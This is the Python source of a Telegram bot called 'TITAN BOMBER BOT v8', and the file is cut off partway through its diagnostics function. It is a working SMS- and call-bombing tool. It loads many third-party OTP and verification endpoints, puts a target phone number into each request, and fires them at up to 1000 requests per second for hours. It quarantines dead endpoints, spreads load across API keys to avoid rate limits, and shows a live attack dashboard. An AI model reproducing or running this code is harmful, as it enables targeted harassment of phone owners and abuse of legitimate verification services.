#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
TITAN BOMBER BOT v8
provide : Bhai Sahab Enjoy  |  owner: @SAVAN_JOD

- SMS bomber + CALL bomber
- real structured endpoints (services.json) with proper method/params/data/headers
- live dashboard: BOMBER ON + number + speed + sent + hit + alive + live console
- speed box: choose speed -> only that speed's box shows, back to menu -> all boxes again
- endpoint health: dead ones get quarantined automatically, alive ones saved in alive.json
- call parser fix: 2XX identifiers + call success words count as HIT
- speed: single session, connection reuse, multi-key parallel dispatch, smart pacing
- multi-key providers: har key alag parallel me fire hoti hai

Run:  python3 main.py
"""
import asyncio
import json
import os
import random
import ssl
import time
import traceback
from collections import Counter, deque
from urllib.parse import urlencode, urlparse

import aiohttp
import providers

try:                      # optional fast json (speed boost)
    import orjson
except Exception:
    orjson = None

try:                      # optional uvloop (2-3x faster event loop)
    import uvloop
    uvloop.install()
except Exception:
    pass

HERE = os.path.dirname(os.path.abspath(__file__))
SERVICES_FILE = os.path.join(HERE, "services.json")
LEGACY_EP_FILE = os.path.join(HERE, "endpoints.json")
ALIVE_FILE = os.path.join(HERE, "alive.json")
CONFIG_FILE = os.path.join(HERE, "config.json")
LOG_FILE = os.path.join(HERE, "crash.log")

TOKEN = os.environ.get("BOT_TOKEN", "").strip()
if not TOKEN:
    try:
        TOKEN = open(os.path.join(HERE, "token.txt"), encoding="utf-8").read().strip()
    except Exception:
        pass

API = "https://api.telegram.org/bot%s/" % TOKEN
UA = ("Mozilla/5.0 (Linux; Android 10; SM-G975F) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36")

BRAND = "ＴＩＴＡＮ ＢＯＭＢＥＲ"
BRAND_LINE = "⚡ <b>Provide : Bhai Sahab Enjoy</b> ⚡"
OWNER_LINE = "👤 Owner : @SAVAN_JOD\n⚡ Provide : Bhai Sahab Enjoy"

# ───────────────────────── stylish text ─────────────────────────

_DIGITS = str.maketrans("0123456789", "𝟎𝟏𝟐𝟑𝟒𝟓𝟔𝟕𝟖𝟗")
_UP = str.maketrans("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
                    "ＡＢＣＤＥＦＧＨＩＪＫＬＭＮＯＰＱＲＳＴＵＶＷＸＹＺ"
                    "ａｂｃｄｅｆｇｈｉｊｋｌｍｎｏｐｑｒｓｔｕｖｗｘｙｚ")


def wide(s):
    return s.translate(_UP)


def bold(s):
    out = []
    for ch in s:
        o = ord(ch)
        if 0x30 <= o <= 0x39:
            out.append(chr(0x1D7CE + o - 0x30))
        elif 0x41 <= o <= 0x5A:
            out.append(chr(0x1D400 + o - 0x41))
        elif 0x61 <= o <= 0x7A:
            out.append(chr(0x1D41A + o - 0x61))
        else:
            out.append(ch)
    return "".join(out)


LINE = "━" * 18

# ───────────────────────── v7 profile fonts + boxes ─────────────────────────
_STYLES = {
    "bold": (0x1D400, 0x1D41A, 0x1D7CE),
    "sans": (0x1D5D4, 0x1D5EE, 0x1D7EC),
    "mono": (0x1D670, 0x1D68A, 0x1D7F6),
}


def fx(s, style="bold"):
    up, lo, dig = _STYLES.get(style, _STYLES["bold"])
    out = []
    for ch in s:
        o = ord(ch)
        if 0x41 <= o <= 0x5A:
            out.append(chr(up + o - 0x41))
        elif 0x61 <= o <= 0x7A:
            out.append(chr(lo + o - 0x61))
        elif 0x30 <= o <= 0x39:
            out.append(chr(dig + o - 0x30))
        else:
            out.append(ch)
    return "".join(out)


BW = 26
MID = "├" + "─" * BW
END = "└" + "─" * BW
OPN = "┌" + "─" * BW


def title_box(big, small=None, icon="✦"):
    out = "╔" + "═" * BW + "╗\n"
    out += "║  %s %s %s\n" % (icon, fx(big), icon)
    if small:
        out += "║  %s\n" % fx(small, "sans")
    out += "╚" + "═" * BW + "╝"
    return out

# ───────────────────────── speeds ─────────────────────────
# (key, label, rate req/s, emoji)
SPEEDS = [
    ("slow", "SLOW", 5, "🐢"),
    ("normal", "NORMAL", 15, "🚶"),
    ("fast", "FAST", 40, "🏃"),
    ("turbo", "TURBO", 90, "⚡"),
    ("high", "HIGH", 180, "🔥"),
    ("extreme", "EXTREME", 350, "💀"),
    ("mega", "MEGA", 600, "☠️"),
    ("insane", "INSANE", 1000, "🧨"),
]
SPEED_MAP = {s[0]: s for s in SPEEDS}
DEFAULT_SPEED = "turbo"
DEFAULT_HOURS = 2.0

# ───────────────────────── config ─────────────────────────
CONFIG = {"hours": DEFAULT_HOURS, "cooldown": 12.0, "admin_id": 0, "global_on": True,
          "rate_limit": 60, "message": "Your verification code is 123456",
          "sender": "TEST", "template": "", "last_use": {}, "vip_only": False, "vip_users": []}


def load_config():
    try:
        d = json.load(open(CONFIG_FILE, encoding="utf-8"))
        if isinstance(d, dict):
            if d.get("hours"):
                CONFIG["hours"] = max(0.05, float(d["hours"]))
            if d.get("cooldown"):
                CONFIG["cooldown"] = max(3.0, float(d["cooldown"]))
            if "admin_id" in d:
                CONFIG["admin_id"] = int(d.get("admin_id") or 0)
            if "global_on" in d:
                CONFIG["global_on"] = bool(d.get("global_on"))
            if "rate_limit" in d:
                CONFIG["rate_limit"] = max(0, int(d.get("rate_limit") or 0))
            for k in ("message", "sender", "template"):
                if d.get(k):
                    CONFIG[k] = str(d[k])
            if "vip_only" in d:
                CONFIG["vip_only"] = bool(d.get("vip_only"))
            if "vip_users" in d:
                CONFIG["vip_users"] = list(d.get("vip_users") or [])
    except Exception:
        pass


def save_config():
    try:
        json.dump(CONFIG, open(CONFIG_FILE, "w", encoding="utf-8"))
    except Exception:
        pass


def log_err(where):
    try:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write("\n===== %s | %s =====\n%s\n" % (where, time.strftime("%Y-%m-%d %H:%M:%S"), traceback.format_exc()))
    except Exception:
        pass


# ───────────────────────── data ─────────────────────────
SERVICES = {"sms": [], "call": []}
ALIVE = {"sms": {}, "call": {}}     # url -> {"ok":n,"fail":n,"ts":...}


def load_services():
    global SERVICES
    try:
        d = json.load(open(SERVICES_FILE, encoding="utf-8"))
        SERVICES = {"sms": list(d.get("sms") or []), "call": list(d.get("call") or [])}
    except Exception:
        SERVICES = {"sms": [], "call": []}
    # optional: legacy flat endpoint list as extra GET fallback
    try:
        e = json.load(open(LEGACY_EP_FILE, encoding="utf-8"))
        if isinstance(e, list) and not SERVICES["sms"]:
            SERVICES["sms"] = [{"name": urlparse(u).netloc or "legacy", "method": "GET",
                                "url": u, "params": {}, "data": {}, "headers": {},
                                "identifier": "", "country": "ANY", "src": "legacy"} for u in e if isinstance(u, str)]
    except Exception:
        pass
    for k in ("sms", "call"):
        SERVICES[k] = [s for s in SERVICES[k] if isinstance(s, dict) and s.get("url")]
    # provider pool (providers.json) — enabled + key wale providers add karo
    try:
        pv = providers.load()
        for k in ("message", "sender", "template"):
            if CONFIG.get(k):
                providers.SETTINGS[k] = CONFIG[k]
        for k in ("sms", "call"):
            have = set(x.get("url") for x in SERVICES[k])
            for sv in pv.get(k) or []:
                if sv.get("url") and sv["url"] not in have:
                    SERVICES[k].append(sv)
                    have.add(sv["url"])
    except Exception:
        log_err("providers.load")


def load_alive():
    global ALIVE
    try:
        d = json.load(open(ALIVE_FILE, encoding="utf-8"))
        if isinstance(d, dict):
            ALIVE = {"sms": dict(d.get("sms") or {}), "call": dict(d.get("call") or {})}
    except Exception:
        pass


def save_alive():
    try:
        json.dump(ALIVE, open(ALIVE_FILE, "w", encoding="utf-8"))
    except Exception:
        pass


# ───────────────────────── telegram helpers ─────────────────────────
_session = None


def get_session():
    global _session
    if _session is None or _session.closed:
        conn = aiohttp.TCPConnector(ssl=False, limit=200)
        _session = aiohttp.ClientSession(connector=conn, timeout=aiohttp.ClientTimeout(total=60), trust_env=True)
    return _session


async def tg(method, payload=None, timeout=60):
    payload = payload or {}
    try:
        async with get_session().post(API + method, json=payload,
                                      timeout=aiohttp.ClientTimeout(total=timeout)) as r:
            return await r.json(content_type=None)
    except Exception:
        log_err("tg:" + method)
        return {}


async def send_msg(chat_id, text, kb=None, reply_kbd=False):
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "HTML",
               "disable_web_page_preview": True}
    if reply_kbd:
        payload["reply_markup"] = reply_kb()
    elif kb is not None:
        payload["reply_markup"] = {"inline_keyboard": kb}
    r = await tg("sendMessage", payload)
    return (r.get("result") or {}).get("message_id") if isinstance(r, dict) else None


async def edit_msg(chat_id, msg_id, text, kb=None):
    payload = {"chat_id": chat_id, "message_id": msg_id, "text": text,
               "parse_mode": "HTML", "disable_web_page_preview": True}
    if kb is not None:
        payload["reply_markup"] = {"inline_keyboard": kb}
    r = await tg("editMessageText", payload)
    if isinstance(r, dict) and not r.get("ok") and "not modified" not in str(r.get("description", "")).lower():
        return False
    return True


async def answer_cb(cb_id, text=None, alert=False):
    payload = {"callback_query_id": cb_id}
    if text:
        payload["text"] = text
        payload["show_alert"] = alert
    await tg("answerCallbackQuery", payload)


def btn(text, data):
    return {"text": text, "callback_data": data}


# ───────────────────────── keyboards ─────────────────────────
REPLY_BTNS = {
    "sms": "⚡ SMS ATTACK",
    "call": "📞 CALL ATTACK",
    "speed": "🚀 SPEED SET",
    "stats": "📡 LIVE STATS",
    "diag": "🧪 TEST API",
    "help": "📖 GUIDE",
}


def reply_kb():
    """bottom keyboard area me hamesha dikhne wale buttons (ReplyKeyboard)"""
    k = REPLY_BTNS
    return {
        "keyboard": [
            [{"text": k["sms"]}, {"text": k["call"]}],
            [{"text": k["speed"]}, {"text": k["stats"]}],
            [{"text": k["diag"]}, {"text": k["help"]}],
        ],
        "resize_keyboard": True,
        "is_persistent": True,
        "one_time_keyboard": False,
    }


def _bar(pct, n=10, on="▰", off="▱"):
    pct = max(0, min(100, int(pct)))
    k = int(round(pct * n / 100.0))
    return on * k + off * (n - k)


def kb_main():
    return [
        [btn("⚡ " + fx("SMS ATTACK"), "go:sms"), btn("📞 " + fx("CALL ATTACK"), "go:call")],
        [btn("🚀 " + fx("SPEED SET"), "speed:view"), btn("📡 " + fx("LIVE STATS"), "status")],
        [btn("🧪 " + fx("TEST API"), "diag"), btn("📖 " + fx("GUIDE"), "help")],
    ]


def kb_back_only(target="menu"):
    return [[btn("◀ " + bold("BACK"), target)]]


def kb_speed(kind):
    """speed selection box — only speed buttons + back"""
    rows = []
    for i in range(0, len(SPEEDS), 2):
        row = []
        for key, label, rate, emo in SPEEDS[i:i + 2]:
            row.append(btn("%s %s · %s/s" % (emo, bold(label), bold(str(rate))), "spd:%s:%s" % (kind, key)))
        rows.append(row)
    rows.append([btn("◀ " + bold("BACK"), "menu")])
    return rows


def kb_ready(kind):
    return [
        [btn("▶ " + bold("LAUNCH"), "start:%s" % kind), btn("⏹ " + bold("STOP"), "stop:%s" % kind)],
        [btn("🚀 " + bold("SPEED"), "speed:%s" % kind), btn("📈 " + bold("STATS"), "status:%s" % kind)],
        [btn("◀ " + bold("HOME"), "menu")],
    ]


def kb_running(kind):
    return [
        [btn("⏹ " + bold("STOP ATTACK"), "stop:%s" % kind)],
        [btn("🚀 " + bold("SPEED"), "speed:%s" % kind), btn("📈 " + bold("STATS"), "status:%s" % kind)],
        [btn("◀ " + bold("HOME"), "menu")],
    ]


# ───────────────────────── state ─────────────────────────
# chat_id -> {"kind": "sms"/"call", "number": str, "speed": key, "attack": Attack, "await": bool}
STATES = {}


def st(chat_id):
    return STATES.setdefault(chat_id, {"kind": "sms", "number": None, "speed": DEFAULT_SPEED,
                                       "attack": None, "await": False})


# ───────────────────────── payload build ─────────────────────────
def _fill(v, number, fmt="raw", ua=UA):
    if isinstance(v, dict):
        return {k: _fill(x, number, fmt, ua) for k, x in v.items()}
    if isinstance(v, list):
        return [_fill(x, number, fmt, ua) for x in v]
    if isinstance(v, str):
        if fmt == "with_plus91":
            repl = "+" + number if not number.startswith("+") else number
        elif fmt == "91-":
            repl = number[:2] + "-" + number[2:] if len(number) > 2 else number
        else:
            repl = number
        phone = number[2:] if len(number) > 10 else number
        return (v.replace("{target}", repl).replace("{phone}", repl).replace("{mobno}", repl)
                 .replace("{mobile}", repl).replace("{cc}", phone)
                 .replace("{intl}", "+" + number).replace("{ua}", ua))
    return v


def build_request(svc, number):
    """returns (method, url, headers, kwargs)"""
    fmt = svc.get("phone_format") or "raw"
    url = _fill(svc["url"], number, fmt)
    params = _fill(svc.get("params") or {}, number, fmt)
    data = _fill(svc.get("data") or {}, number, fmt)
    headers = {k: v for k, v in (svc.get("headers") or {}).items()
               if k.lower() not in ("content-length", "host")}
    headers = _fill(headers, number, fmt)
    headers.setdefault("User-Agent", UA)
    headers.setdefault("Accept-Language", "en-IN,en;q=0.9")
    if svc.get("_pid"):
        try:
            url, params, data, headers = providers.fill_key(svc, url, params, data, headers)
        except Exception:
            pass
    cookies = _fill(svc.get("cookies") or {}, number, fmt)
    method = (svc.get("method") or "GET").upper()
    kwargs = {"headers": headers}
    if cookies:
        kwargs["cookies"] = cookies
    if method == "GET":
        if params:
            url += ("&" if "?" in url else "?") + urlencode(params)
        if data and isinstance(data, dict):
            if "?" not in url:
                url += "?" + urlencode(data)
    else:
        ct = {k.lower(): v for k, v in headers.items()}.get("content-type", "")
        if isinstance(data, str):
            kwargs["data"] = data
            kwargs.setdefault("headers", headers)
        elif "json" in ct:
            kwargs["json"] = data
        else:
            kwargs["data"] = data
    return method, url, kwargs


OK_WORDS = ("otp sent", "sent successfully", "otp successfully", "otp send successfully",
            "sent otp", "code sent", "sms sent", "verification code sent", "otp has been sent",
            "link to the app has been sent", "message sent", '"sent"', '"success":true',
            '"success": true', '"status":"success"', '"status": "success"',
            '"status":200', '"status": 200', '"code":200', '"code": 200')

# CALL endpoints: response me kaunse words = call lag gaya
CALL_WORDS = ("call initiated", "call has been initiated", "call placed",
              "call placed successfully", "calling you", "will call you", "will call",
              "call_id", "callid", "call request", "callrequest", "call successful",
              "successfully initiated", "call is being placed", "otp call",
              "voice call", "verification call", "call triggered", "call trigged",
              "call done", "call queued", "request accepted", "call in progress",
              "call scheduled", "sent otp on call", "otp on call")

BAD_WORDS = ("invalid", "not valid", "not a valid", "error", "fail", "false", "not found",
             "expired", "denied", "required", "missing", "unauthor", "blocked", "too many",
             "captcha", "not allowed", "unsupported", "no such", "does not exist",
             "please enter", "limit exceeded", "not registered", "not exist",
             "wrong", "signature", "unsuccessful", "شماره همراه اشتباه", "اشتباه",
             "نامعتبر", "خطا", "محدود")

STATUS_IDENT_OK = ("2xx", "200", "201", "202", "any", "ok", "http200", "200ok")


def judge(svc, code, body):
    """success? -> (ok, reason). Sirf clear success pe HIT."""
    ident = (svc.get("identifier") or "").strip()
    low = (body or "").lower()
    if code == 0:
        return False, "conn"
    if code in (400, 401, 403, 404, 405, 406, 415, 419, 422, 429, 475, 490, 500, 502, 503, 504, 512):
        return False, "http%d" % code
    bad = any(w in low for w in BAD_WORDS)

    if ident:
        il = ident.lower()
        # status-code marker (2XX / 200) => 2xx status hi success hai (CALL endpoints yahi use karte hain)
        if il in STATUS_IDENT_OK:
            if 200 <= code < 300:
                return True, "2xx"
            return False, "http%d" % code
        if il in low:
            return True, "match"
        # identifier body me nahi mila -> clear call/success word ho to accept
        if not bad and any(w in low for w in CALL_WORDS):
            return True, "call"
        return False, "nomatch"

    for w in OK_WORDS + CALL_WORDS:
        if w in low and not bad:
            return True, "word"
    if not bad and 200 <= code < 300 and len(low.strip()) < 120 and low.strip() not in ("", "ok", "{}", "[]"):
        return True, "2xx"
    return False, "http%d" % code


# ───────────────────────── attack engine ─────────────────────────
class Attack:
    def __init__(self, kind, number, speed_key):
        self.kind = kind
        self.number = number
        self.speed_key = speed_key
        self.rate = SPEED_MAP[speed_key][2]
        self.label = SPEED_MAP[speed_key][1]
        self.alive_db = ALIVE.get(kind, {})
        # alive-known endpoints first, then the rest
        self.services = sorted(list(SERVICES[kind]),
                               key=lambda x: -(self.alive_db.get(x["url"], {}).get("ok", 0)))
        self.stop_flag = False
        self.sent = 0
        self.hit = 0
        self.codes = Counter()
        self.alive = set(u for u, a in self.alive_db.items() if a.get("ok", 0) > 0)
        self.next_ok = {}      # url -> ts (reserved / cooldown)
        # pool bada ho to cooldown chhota — warna high speed par pool khatam ho jata hai
        # floor 0.6s: 800+ endpoints ke saath 1000/s tak reachable
        self.cooldown = max(0.6, min(float(CONFIG["cooldown"]),
                                      len(self.services) / max(1, self.rate)))
        self.started = 0.0
        self.ends = 0.0
        self.workers = 0
        self.task = None
        self.cursor = 0
        self.events = deque(maxlen=8)   # live console: last few request results

    # -------- picking endpoints --------
    def pick(self):
        """reserve an endpoint: sets next_ok before the request goes out.
        Pehle 64 slots scan (fast), na mile to full scan (rare)."""
        if not self.services:
            return None
        now = time.time()
        n = len(self.services)
        cur = self.cursor
        lim = 64 if n > 64 else n
        for i in range(lim):
            s = self.services[(cur + i) % n]
            u = s["url"]
            if self.next_ok.get(u, 0) <= now:
                self.cursor = (cur + i + 1) % n
                self.next_ok[u] = now + self.cooldown
                return s
        best, best_ts = None, None
        for i in range(n):
            s = self.services[(cur + i) % n]
            ts = self.next_ok.get(s["url"], 0)
            if best is None or ts < best_ts:
                best, best_ts = s, ts
        if best is not None and best_ts - now < 0.5:
            self.next_ok[best["url"]] = now + self.cooldown
            return best
        return None

    # -------- one request --------
    async def fire(self, sess, svc):
        self.sent += 1
        try:
            method, url, kwargs = build_request(svc, self.number)
            async with sess.request(method, url, timeout=aiohttp.ClientTimeout(total=10),
                                    allow_redirects=True, **kwargs) as r:
                code = r.status
                body = await r.text(errors="ignore")
                if len(body) > 4000:
                    body = body[:4000]
        except Exception:
            code, body = 0, ""
        ok, why = judge(svc, code, body)
        if svc.get("_pid"):
            try:
                providers.report(svc, ok, code)
            except Exception:
                pass
        self.codes[code] += 1
        u = svc["url"]
        now = time.time()
        if ok:
            self.hit += 1
            self.alive.add(u)
            a = ALIVE[self.kind].setdefault(u, {"ok": 0, "fail": 0})
            a["ok"] = a.get("ok", 0) + 1
            a["ts"] = int(now)
            self.next_ok[u] = now + self.cooldown
        else:
            a = ALIVE[self.kind].setdefault(u, {"ok": 0, "fail": 0})
            a["fail"] = a.get("fail", 0) + 1
            if code in (0, 401, 403, 404, 405, 406, 415, 429, 500, 502, 503, 504):
                self.next_ok[u] = now + (60 if code == 0 else 20)   # quarantine
            else:
                self.next_ok[u] = now + self.cooldown * 2
        self.events.append((ok, code))
        return ok

    # -------- workers --------
    async def _send(self, sess, svc, sem):
        try:
            await self.fire(sess, svc)
        except Exception:
            pass
        finally:
            sem.release()

    async def run(self):
        """rate-paced dispatcher: ek slot = ek request, concurrency semaphore se cap.
        Isse workers ki latency se rate nahi girta — 350/s par 350-500 requests ek saath."""
        self.started = time.time()
        self.ends = self.started + CONFIG["hours"] * 3600
        if not self.services:
            return
        conc = min(2000, max(200, int(self.rate * 1.5)))
        self.workers = conc
        conn = aiohttp.TCPConnector(ssl=False, limit=0, limit_per_host=0,
                                    ttl_dns_cache=300, enable_cleanup_closed=True)
        sem = asyncio.Semaphore(conc)
        pending = set()
        try:
            kw = {"connector": conn, "timeout": aiohttp.ClientTimeout(total=20, connect=6),
                  "trust_env": True}
            if orjson is not None:
                kw["json_serialize"] = orjson.dumps
            async with aiohttp.ClientSession(**kw) as sess:
                next_slot = time.time()
                while not self.stop_flag and time.time() < self.ends:
                    svc = self.pick()
                    if svc is None:
                        await asyncio.sleep(0.01)
                        continue
                    await sem.acquire()
                    t = asyncio.create_task(self._send(sess, svc, sem))
                    pending.add(t)
                    t.add_done_callback(pending.discard)
                    next_slot += 1.0 / max(1, self.rate)
                    delay = next_slot - time.time()
                    if delay > 0:
                        await asyncio.sleep(delay)
                    elif delay < -1.0:
                        next_slot = time.time()
                if pending:
                    await asyncio.gather(*list(pending), return_exceptions=True)
        except Exception:
            log_err("attack.run")
        self.stop_flag = True
        save_alive()

    def stop(self):
        self.stop_flag = True

    # -------- dashboard --------
    def stats(self):
        el = max(0.0, time.time() - self.started) if self.started else 0.0
        left = max(0.0, self.ends - time.time()) if self.ends else CONFIG["hours"] * 3600
        return el, left

    def dash_text(self):
        el, left = self.stats()
        total = max(1.0, el + left)
        pct = 100.0 * el / total
        ok_codes = sum(v for k, v in self.codes.items() if 200 <= k < 300)
        bad_codes = sum(v for k, v in self.codes.items() if k >= 400)
        conn = self.codes.get(0, 0)
        alive_total = len(self.alive)
        running = (not self.stop_flag) and time.time() < self.ends
        rps = (self.sent / el) if el > 1 else 0.0
        head = "🟢 " + bold("RUNNING") if running else "🔴 " + bold("STOPPED")

        def hms(s):
            return "%02d:%02d" % (int(s) // 60, int(s) % 60)

        kind_tag = "SMS" if self.kind == "sms" else "CALL"
        cons = []
        for ok, cd in list(self.events)[-3:][::-1]:
            mark = "✅" if ok else ("⏱" if cd == 429 else "❌")
            cons.append("│  %s %s  ·  %s" % (mark, kind_tag, cd))
        while len(cons) < 3:
            cons.append("│  · · ·")
        return (
            "%s\n"
            "┌─ 🎯 %s\n│  <code>%s</code>\n"
            "├─ 🚀 %s\n│  %s · %s req/s\n"
            "├─ %s\n│  ⏳ %s / %s   ·   %s%%\n"
            "%s\n"
            "│  %s\n"
            "│  📤 %s  %s\n"
            "│  🎯 %s  %s\n"
            "│  🔥 %s  %s/s\n"
            "│  📊 %s:%s  %s:%s  %s:%s\n"
            "│  📡 %s  %s/%s\n"
            "%s\n"
            "┌─ 📜 %s\n"
            "%s\n"
            "%s"
        ) % (
            title_box("TITAN BOMBER", kind_tag + " PROFILE", "⚡"),
            fx("TARGET"), self.number,
            fx("SPEED"), bold(self.label), bold(str(self.rate)),
            head,
            hms(el), hms(left), int(pct),
            MID,
            _bar(pct, 12, "▰", "▱") + "  " + bold(str(int(pct)) + "%"),
            fx("SENT"), bold(str(self.sent)),
            fx("HIT"), bold(str(self.hit)),
            fx("RATE"), bold("%.1f" % rps),
            bold("200"), bold(str(ok_codes)), bold("4xx"), bold(str(bad_codes)),
            bold("err"), bold(str(conn)),
            fx("ALIVE"), bold(str(alive_total)), bold(str(len(self.services))),
            END,
            fx("CONSOLE"), "\n".join(cons), END,
        )


# ───────────────────────── screens ─────────────────────────
def _card(title, icon="⚡"):
    return title_box(title, None, icon)


def main_menu_text(chat_id):
    s = STATES.get(chat_id) or {}
    num = s.get("number")
    sp = SPEED_MAP.get(s.get("speed") or DEFAULT_SPEED)
    try:
        prov = len(json.load(open(os.path.join(HERE, "providers.json"), encoding="utf-8")).get("providers") or [])
    except Exception:
        prov = len([x for x in SERVICES["sms"] + SERVICES["call"] if x.get("_pid")])
    online = CONFIG.get("global_on", True)
    return (
        "%s\n"
        "%s\n"
        "┌─ 🎯 %s\n│  <code>%s</code>\n"
        "├─ 🚀 %s\n│  %s · %s/s\n"
        "├─ 📡 %s\n│  💬 %s SMS   📞 %s CALL\n"
        "├─ 🔌 %s\n│  %s\n"
        "├─ 🟢 %s\n│  %s\n"
        "%s\n"
        "  %s  %s\n"
        "        👇 %s"
    ) % (title_box("TITAN BOMBER", "HUD · V8 PROFILE"),
         BRAND_LINE,
         fx("TARGET"), num or "-",
         fx("SPEED"), bold(sp[1]), bold(str(sp[2])),
         fx("POOL"), bold(str(len(SERVICES["sms"]))), bold(str(len(SERVICES["call"]))),
         fx("PROVIDER"), bold(str(prov)),
         fx("SERVICE"), "🟢 " + bold("ONLINE") if online else "🔴 " + bold("OFFLINE"),
         END, _bar(100, 12, "▰", "▱"), fx("STANDBY", "sans"),
         fx("TAP A BUTTON BELOW", "sans"))


def speed_box_text(kind, chat_id):
    s = STATES.get(chat_id) or {}
    num = s.get("number") or "-"
    sp = SPEED_MAP.get(s.get("speed") or DEFAULT_SPEED)
    title = "SMS ATTACK" if kind == "sms" else "CALL ATTACK"
    return (
        "%s\n"
        "┌─ 🎯 %s\n│  <code>%s</code>\n"
        "├─ ⚡ %s\n│  %s · %s/s\n"
        "%s\n"
        "  %s  %s\n"
        "        👇 %s"
    ) % (title_box(title, "SPEED PROFILE", "⚡" if kind == "sms" else "📞"),
         fx("TARGET"), num, fx("NOW"), bold(sp[1]), bold(str(sp[2])),
         END, _bar(40, 12, "▰", "▱"), fx("PICK A SPEED", "sans"),
         fx("SPEED SELECT", "sans"))


def ready_box_text(kind, chat_id):
    s = STATES.get(chat_id) or {}
    num = s.get("number") or "-"
    sp = SPEED_MAP.get(s.get("speed") or DEFAULT_SPEED)
    title = "SMS ATTACK" if kind == "sms" else "CALL ATTACK"
    return (
        "%s\n"
        "┌─ 🎯 %s\n│  <code>%s</code>\n"
        "├─ 🚀 %s\n│  %s · %s/s\n"
        "├─ 📡 %s\n│  %s endpoints\n"
        "├─ ⏳ %s\n│  %s h\n"
        "%s\n"
        "  %s  %s\n"
        "        👇 %s"
    ) % (title_box(title, "READY PROFILE", "⚡" if kind == "sms" else "📞"),
         fx("TARGET"), num, fx("SPEED"), bold(sp[1]), bold(str(sp[2])),
         fx("POOL"), bold(str(len(SERVICES[kind]))), fx("DURATION"), bold(str(CONFIG["hours"])),
         END, _bar(100, 12, "▰", "▱"), fx("READY", "sans"),
         fx("PRESS LAUNCH TO START", "sans"))


def ask_number_text(kind):
    title = "SMS ATTACK" if kind == "sms" else "CALL ATTACK"
    return (
        "%s\n"
        "┌─ 🎯 %s\n"
        "│  e.g. <code>919027947306</code>\n"
        "%s\n"
        "        👇 %s"
    ) % (title_box(title, "TARGET PROFILE", "⚡" if kind == "sms" else "📞"),
         fx("SEND TARGET NUMBER"), END, fx("WAITING FOR NUMBER", "sans"))


def help_text():
    return (
        "%s\n"
        "┌─ 📖 %s\n"
        "│  1️⃣ ⚡ %s / 📞 %s\n"
        "│  2️⃣ %s\n"
        "│  3️⃣ 🚀 %s\n"
        "│  4️⃣ ▶ %s\n"
        "%s\n"
        "┌─ ⌨ %s\n"
        "│  /start — menu\n│  /bomb — SMS attack\n│  /call — CALL attack\n"
        "│  /speed — speed select\n│  /status — live stats\n│  /stop — stop\n│  /diag — API test\n"
        "│  /providers — provider list\n│  /on · /off — service (admin)\n"
        "│  /addkey <id> <key> — key add (admin)\n│  /setrate <sec> — rate limit\n"
        "│  /setadmin <chat_id> — admin set\n│  /help — guide\n"
        "%s\n"
        "%s"
    ) % (
        title_box("TITAN GUIDE", "HELP PROFILE", "📖"),
        fx("STEPS"),
        fx("SMS ATTACK"), fx("CALL ATTACK"),
        fx("send number") + " (country code, e.g. <code>919027947306</code>)",
        fx("pick speed"), fx("LAUNCH — live HUD starts"),
        END, fx("COMMANDS"), END, OWNER_LINE,
    )


# ───────────────────────── dashboard loop ─────────────────────────
DASH_TASKS = {}


async def dash_loop(chat_id, attack, msg_id):
    try:
        while True:
            await asyncio.sleep(2)
            atk = STATES.get(chat_id, {}).get("attack")
            if atk is not attack:
                break
            running = (not attack.stop_flag) and time.time() < attack.ends
            txt = attack.dash_text()
            kb = kb_running(attack.kind) if running else kb_ready(attack.kind)
            await edit_msg(chat_id, msg_id, txt, kb)
            if not running:
                if STATES.get(chat_id, {}).get("attack") is attack:
                    STATES[chat_id]["attack"] = None
                break
    except Exception:
        log_err("dash_loop")
    finally:
        DASH_TASKS.pop(chat_id, None)


def start_dashboard(chat_id, attack, msg_id):
    t = DASH_TASKS.get(chat_id)
    if t and not t.done():
        t.cancel()
    DASH_TASKS[chat_id] = asyncio.create_task(dash_loop(chat_id, attack, msg_id))


# ───────────────────────── actions ─────────────────────────
def is_admin(chat_id):
    aid = int(CONFIG.get("admin_id") or 0)
    return aid == 0 or int(chat_id) == aid


def is_vip(chat_id):
    if not CONFIG.get("vip_only"):
        return True
    if is_admin(chat_id):
        return True
    return str(chat_id) in [str(x) for x in (CONFIG.get("vip_users") or [])]


async def do_start(chat_id, kind, msg_id):
    s = st(chat_id)
    if not CONFIG.get("global_on", True) and not is_admin(chat_id):
        await send_msg(chat_id, "🔴 " + bold("SERVICE OFF") + "\nAdmin ne bomber band kar diya hai.",
                       kb_back_only())
        return
    if s.get("attack") is not None:
        await send_msg(chat_id, "⚠️ " + bold("PEHLE CHAL RAHA HAI") + "\nPehle ▲ STOP dabao.", kb_back_only())
        return
    if not s.get("number"):
        await send_msg(chat_id, "📱 " + bold("NAUMBER BHEJO") + "\nCountry code ke sath, e.g. <code>919027947306</code>")
        s["await"] = True
        s["kind"] = kind
        return
    if not SERVICES[kind]:
        await send_msg(chat_id, "❌ " + bold("KOI ENDPOINT NAHI") + "\n" + bold("services.json") + " check karo.")
        return
    rl = int(CONFIG.get("rate_limit") or 0)
    if rl and not is_admin(chat_id):
        now = time.time()
        last = float((CONFIG.get("last_use") or {}).get(s["number"], 0))
        if now - last < rl:
            await send_msg(chat_id, "⏳ " + bold("RATE LIMIT") + "\nYe number <code>%s</code> %d sec baad try karo."
                           % (s["number"], int(rl - (now - last))), kb_back_only())
            return
        CONFIG.setdefault("last_use", {})[s["number"]] = now
        save_config()
    atk = Attack(kind, s["number"], s.get("speed") or DEFAULT_SPEED)
    s["attack"] = atk
    atk.task = asyncio.create_task(atk.run())
    await edit_msg(chat_id, msg_id, atk.dash_text(), kb_running(kind))
    start_dashboard(chat_id, atk, msg_id)


async def do_stop(chat_id, kind, msg_id):
    s = st(chat_id)
    atk = s.get("attack")
    if atk is None:
        await edit_msg(chat_id, msg_id, ready_box_text(kind, chat_id), kb_ready(kind))
        return
    atk.stop()
    await edit_msg(chat_id, msg_id, atk.dash_text(), kb_ready(kind))
    s["attack"] = None


# ───────────────────────── diag ─────────────────────────
DIAG_BUSY = set()


async def do_diag(chat_id, msg_id):
    if chat_id in DIAG_BUSY:
        return
    DIAG_BUSY.add(chat_id)
    try:
        num = (STATES.get(chat_id) or {}).get("number") or "919999999999"
